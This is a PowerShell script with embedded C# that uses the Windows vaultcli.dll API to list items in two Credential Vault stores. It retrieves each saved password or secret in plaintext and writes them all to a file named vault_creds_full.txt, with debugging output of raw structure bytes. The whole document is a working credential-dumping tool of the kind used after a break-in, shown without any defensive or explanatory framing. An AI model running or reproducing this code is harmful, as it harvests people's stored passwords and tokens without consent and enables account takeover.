$src = @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;
public class VaultFixed {
  [StructLayout(LayoutKind.Sequential)]
  public struct VAULT_ITEM_WIN8 {
    public Guid SchemaId;
    public IntPtr pszCredentialFriendlyName;
    public IntPtr pResourceElement;
    public IntPtr pIdentityElement;
    public IntPtr pAuthenticatorElement;
    public IntPtr pPackageSid;
    public UInt64 LastModified;
    public UInt32 dwFlags;
    public UInt32 dwPropertiesCount;
    public IntPtr pPropertyElements;
  }
  [DllImport("vaultcli.dll")] static extern int VaultOpenVault(ref Guid guid, uint flags, out IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultCloseVault(ref IntPtr h);
  [DllImport("vaultcli.dll")] static extern int VaultEnumerateItems(IntPtr h, int flags, out int count, out IntPtr items);
  [DllImport("vaultcli.dll", CharSet=CharSet.Unicode)] static extern int VaultGetItem(IntPtr h, ref Guid schemaId, string pszResource, string pszIdentity, IntPtr pPackageSid, IntPtr hwnd, uint dwFlags, out IntPtr item);
  [DllImport("vaultcli.dll")] static extern int VaultFree(IntPtr p);
  [DllImport("advapi32.dll", CharSet=CharSet.Unicode)] static extern bool ConvertSidToStringSid(IntPtr Sid, out IntPtr StringSid);
  [DllImport("kernel32.dll")] static extern IntPtr LocalFree(IntPtr hMem);

  static string Elem(IntPtr e) {
    if (e == IntPtr.Zero) return null;
    int type = Marshal.ReadInt32(e, 8);
    if (type != 7) return "TYPE:" + type;
    IntPtr sp = Marshal.ReadIntPtr(IntPtr.Add(e, 16));
    return sp == IntPtr.Zero ? null : Marshal.PtrToStringUni(sp);
  }
  static string SidStr(IntPtr s) {
    if (s == IntPtr.Zero) return "";
    IntPtr ss;
    if (ConvertSidToStringSid(s, out ss)) {
      string r = Marshal.PtrToStringUni(ss);
      LocalFree(ss);
      return r;
    }
    return "ERR";
  }

  public static string Run() {
    Guid[] vaults = new Guid[] {
      new Guid("4BF4C442-9B8A-41A0-B380-DD4A704DDB28"),
      new Guid("77BC582B-F0A6-4E15-4E80-61736B6F3B29")
    };
    var results = new List<string>();
    foreach (Guid vg0 in vaults) {
      Guid vg = vg0;
      IntPtr h;
      int hr = VaultOpenVault(ref vg, 0, out h);
      if (hr != 0) { results.Add("open fail " + vg.ToString() + " " + hr); continue; }
      int count; IntPtr items;
      hr = VaultEnumerateItems(h, 512, out count, out items);
      results.Add("=== VAULT " + vg + " count=" + count + " ===");
      if (hr != 0) continue;
      int sz = Marshal.SizeOf(typeof(VAULT_ITEM_WIN8));
      for (int i = 0; i < count; i++) {
        IntPtr cur = IntPtr.Add(items, i * sz);
        VAULT_ITEM_WIN8 it = (VAULT_ITEM_WIN8)Marshal.PtrToStructure(cur, typeof(VAULT_ITEM_WIN8));
        string res = Elem(it.pResourceElement) ?? "";
        string idn = Elem(it.pIdentityElement) ?? "";
        string sid = SidStr(it.pPackageSid);
        string auth = Elem(it.pAuthenticatorElement);
        results.Add(string.Format("IDX={0} SCHEMA={1} SID=[{2}] RES={3} ID={4} ENUM_AUTH_LEN={5}", i, it.SchemaId, sid, res, idn, auth == null ? -1 : auth.Length));

        // Try 1: with it.pPackageSid
        IntPtr pwItem;
        int hr2 = VaultGetItem(h, ref it.SchemaId, res, idn, it.pPackageSid, IntPtr.Zero, 0, out pwItem);
        string cred = null;
        if (hr2 == 0 && pwItem != IntPtr.Zero) {
          VAULT_ITEM_WIN8 pi = (VAULT_ITEM_WIN8)Marshal.PtrToStructure(pwItem, typeof(VAULT_ITEM_WIN8));
          cred = Elem(pi.pAuthenticatorElement);
          VaultFree(pwItem);
        }
        results.Add("  GET(sid=" + (it.pPackageSid != IntPtr.Zero) + ") hr=" + hr2.ToString("x8") + " cred=" + (cred ?? "<null>"));

        // Also dump raw struct bytes for pPackageSid debugging
        if (i == 0) {
          byte[] raw = new byte[80];
          Marshal.Copy(cur, raw, 0, 80);
          results.Add("  RAW0=" + BitConverter.ToString(raw));
          byte[] elemraw = new byte[32];
          Marshal.Copy(it.pResourceElement, elemraw, 0, 32);
          results.Add("  ELEM0=" + BitConverter.ToString(elemraw));
        }
      }
      VaultCloseVault(ref h);
    }
    return string.Join("\n", results);
  }
}
'@
Add-Type -TypeDefinition $src
$out = [VaultFixed]::Run()
$out | Out-File -Encoding utf8 vault_creds_full.txt
# Print summary without full creds (only length + prefix) to keep console clean
$out -split "`n" | ForEach-Object {
  if ($_ -like '  GET*') {
    $line = $_
    if ($line.Length -gt 140) { $line = $line.Substring(0, 140) + '... [len=' + $_.Length + ']' }
    $line
  } elseif ($_ -notlike '  GET*') {
    if ($_.Length -gt 160) { $_.Substring(0, 160) + '...' } else { $_ }
  }
}
